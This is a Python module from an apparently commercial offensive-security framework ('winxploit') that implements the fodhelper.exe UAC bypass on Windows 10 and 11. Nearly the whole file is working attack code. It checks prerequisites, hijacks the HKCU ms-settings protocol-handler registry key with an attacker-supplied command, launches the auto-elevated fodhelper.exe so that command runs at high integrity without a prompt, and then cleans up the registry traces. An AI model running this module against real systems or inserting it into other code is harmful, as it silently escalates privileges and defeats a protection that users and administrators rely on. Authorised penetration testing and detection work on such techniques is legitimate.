"""
winxploit.modules.escalation.uac.fodhelper - Fodhelper UAC Bypass
==================================================================

Bypasses UAC by abusing the ``fodhelper.exe`` auto-elevated binary.

``fodhelper.exe`` (Features On Demand Helper) is a Microsoft-signed
binary that auto-elevates when launched.  Before opening its intended
target, it queries the ``ms-settings`` protocol handler from
``HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command``.

By hijacking this registry key to point to an attacker-controlled
command, the payload is executed with **high integrity** without
triggering a UAC prompt.

Attack flow:
    1. Create ``HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command``
       with the payload as the ``(Default)`` value.
    2. Set ``DelegateExecute`` to an empty string (required).
    3. Launch ``fodhelper.exe``.
    4. ``fodhelper.exe`` reads the hijacked handler and executes the
       payload as high integrity.
    5. Cleanup: delete the registry keys.

Prerequisites:
    - User must be a member of the local Administrators group.
    - Current integrity level must be **Medium** (UAC not yet bypassed).
    - UAC ``ConsentPromptBehaviorAdmin`` must not be set to ``2``
      (Always Notify).

Compatible OS: Windows 10, Windows 11

MITRE ATT&CK: T1548.002 (Abuse Elevation Control Mechanism:
               Bypass User Account Control)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_REG_KEY = r"HKCU\Software\Classes\ms-settings\Shell\Open\command"
_DELEGATE_EXECUTE = "DelegateExecute"

# Multi-locale integrity level patterns for whoami /groups output
_HIGH_INTEGRITY = (
    "high mandatory level",
    "hohe verbindlichkeitsstufe",
    "niveau obligatoire élevé",
    "nivel obligatorio alto",
)
_MEDIUM_INTEGRITY = (
    "medium mandatory level",
    "mittlere verbindlichkeitsstufe",
    "niveau obligatoire moyen",
    "nivel obligatorio medio",
)
_SYSTEM_INTEGRITY = (
    "system mandatory level",
    "systemverbindlichkeitsstufe",
    "niveau obligatoire système",
    "nivel obligatorio del sistema",
)


class FodhelperBypass(BaseModule):
    """Bypass UAC using ``fodhelper.exe`` ms-settings protocol handler
    hijack to execute a command with high integrity.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/uac/fodhelper"
    description = (
        "UAC bypass via fodhelper.exe ms-settings protocol handler "
        "hijack (high integrity execution without UAC prompt)"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1548/002/",
        "https://pentestlab.blog/2017/06/07/uac-bypass-fodhelper/",
        "https://winscripting.blog/2017/05/12/first-entry-welcome-and-uac-bypass/",
    ]
    mitre_attack = ["T1548.002"]
    target_os = ["Windows 10", "Windows 11"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Registry key creation under HKCU\\Software\\Classes\\ms-settings",
        "Process creation (fodhelper.exe, payload)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    _registry_created: bool

    def __init__(self) -> None:
        self._registry_created = False
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute with high integrity",
            option_type=OptionType.STRING,
            required=True,
            default="cmd.exe /c whoami > C:\\Windows\\Temp\\uac_bypass.txt",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Pre-flight checks for the fodhelper UAC bypass."""
        try:
            checks_passed, details = await self._preflight_checks(session)
            if not checks_passed:
                return CheckResult.not_vulnerable(details=details)

            # Check for Windows 11 22H2+ (build >= 22621) where fodhelper
            # ms-settings handler hijack was patched.
            stdout, _, rc = await self._exec(
                session,
                'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion" '
                '/v CurrentBuildNumber',
            )
            if rc == 0 and stdout:
                match = re.search(r"CurrentBuildNumber\s+REG_SZ\s+(\d+)", stdout)
                if match:
                    build = int(match.group(1))
                    if build >= 22621:
                        return CheckResult.not_vulnerable(
                            details="fodhelper patched in Windows 11 22H2+"
                        )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=details,
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute the fodhelper UAC bypass."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  UAC Bypass -- fodhelper.exe")
        output_lines.append("=" * 70)
        output_lines.append("")

        command = sanitize_command_arg(self.get_option("COMMAND"))

        try:
            # Pre-flight
            output_lines.append("[*] Running pre-flight checks ...")
            passed, details = await self._preflight_checks(session)
            if not passed:
                return ModuleResult.failure(
                    error=f"Pre-flight check failed: {details}",
                    output="\n".join(output_lines),
                )
            output_lines.append(f"[+] {details}")
            output_lines.append("")

            # Step 1: Create registry key with payload
            output_lines.append("[*] Setting up ms-settings protocol handler hijack ...")
            output_lines.append(f"[*] Registry key: {_REG_KEY}")
            output_lines.append(f"[*] Payload: {command}")

            # Set (Default) value to payload
            _, stderr, rc = await self._exec(
                session,
                f'reg add "{_REG_KEY}" /ve /t REG_SZ /d "{command}" /f',
            )
            if rc != 0:
                return ModuleResult.failure(
                    error=f"Failed to set registry default value: {stderr.strip()}",
                    output="\n".join(output_lines),
                )

            # Set DelegateExecute to empty string
            _, stderr, rc = await self._exec(
                session,
                f'reg add "{_REG_KEY}" /v {_DELEGATE_EXECUTE} /t REG_SZ /d "" /f',
            )
            if rc != 0:
                return ModuleResult.failure(
                    error=f"Failed to set DelegateExecute: {stderr.strip()}",
                    output="\n".join(output_lines),
                )

            self._registry_created = True
            output_lines.append("[+] Registry keys configured")
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.REGISTRY,
                    path=_REG_KEY,
                    action=ArtifactAction.CREATED,
                    cleanup_command='reg delete "HKCU\\Software\\Classes\\ms-settings" /f',
                    description="ms-settings protocol handler hijack for UAC bypass",
                )
            )
            output_lines.append("")

            # Step 2: Launch fodhelper.exe
            output_lines.append("[*] Launching fodhelper.exe (auto-elevated) ...")
            stdout, stderr, rc = await self._exec(
                session,
                "cmd.exe /c start /b fodhelper.exe",
            )

            # fodhelper.exe launches asynchronously; give it a moment
            await self._exec(session, "ping -n 3 127.0.0.1 >nul")

            output_lines.append("[+] fodhelper.exe launched")
            output_lines.append(
                "[+] Payload should execute with high integrity"
            )
            output_lines.append("")

            # Step 3: Verify (if command wrote output)
            if "uac_bypass.txt" in command:
                stdout, _, rc = await self._exec(
                    session,
                    "type C:\\Windows\\Temp\\uac_bypass.txt 2>nul",
                )
                if rc == 0 and stdout.strip():
                    output_lines.append(
                        f"[+] Verification: command ran as {stdout.strip()}"
                    )
                else:
                    output_lines.append(
                        "[*] Verification file not found (payload may still be executing)"
                    )
            else:
                output_lines.append(
                    "[*] No automatic verification available for custom commands"
                )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Fodhelper bypass execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  UAC BYPASS COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "bypass_method": "fodhelper",
                "registry_key": _REG_KEY,
                "command": command,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1548.002"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the ms-settings registry hijack."""
        if self._registry_created:
            _, _, rc = await self._exec(
                session,
                r'reg delete "HKCU\Software\Classes\ms-settings" /f',
            )
            return rc == 0
        return True

    # ======================================================================
    # Pre-flight checks (shared by all UAC bypass modules)
    # ======================================================================

    async def _preflight_checks(
        self, session: Any
    ) -> tuple[bool, str]:
        """Run standard UAC bypass pre-flight checks.

        Returns (passed, details_string).
        """
        # Check 1: User is in Administrators group
        stdout, _, rc = await self._exec(
            session, "whoami /groups"
        )
        if rc != 0 or not stdout:
            return False, "Unable to enumerate group membership"

        if "S-1-5-32-544" not in stdout:
            return False, "Current user is not a member of the local Administrators group"

        # Check 2: Current integrity level is Medium (UAC not already bypassed)
        integrity = "Unknown"
        lower = stdout.lower()
        if any(kw in lower for kw in _HIGH_INTEGRITY):
            return False, "Already running with High integrity -- UAC bypass not needed"
        if any(kw in lower for kw in _SYSTEM_INTEGRITY):
            return False, "Already running as SYSTEM -- UAC bypass not needed"
        if any(kw in lower for kw in _MEDIUM_INTEGRITY):
            integrity = "Medium"

        # Check 3: UAC consent level
        stdout, _, rc = await self._exec(
            session,
            'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\'
            'Policies\\System" /v ConsentPromptBehaviorAdmin',
        )
        consent_level = -1
        if rc == 0 and stdout:
            match = re.search(r"ConsentPromptBehaviorAdmin\s+REG_DWORD\s+0x(\w+)", stdout)
            if match:
                consent_level = int(match.group(1), 16)

        if consent_level == 2:
            return False, (
                "ConsentPromptBehaviorAdmin is set to 2 (Always Notify) -- "
                "this bypass will not work silently"
            )

        # Check 4: OS version compatibility
        stdout, _, rc = await self._exec(
            session,
            'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion" /v ProductName',
        )
        os_name = ""
        if rc == 0 and stdout:
            match = re.search(r"ProductName\s+REG_SZ\s+(.+)", stdout)
            if match:
                os_name = match.group(1).strip()

        details = (
            f"UAC bypass prerequisites met: Administrators group member, "
            f"{integrity} integrity, consent_level={consent_level}"
        )
        if os_name:
            details += f", OS={os_name}"

        return True, details

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
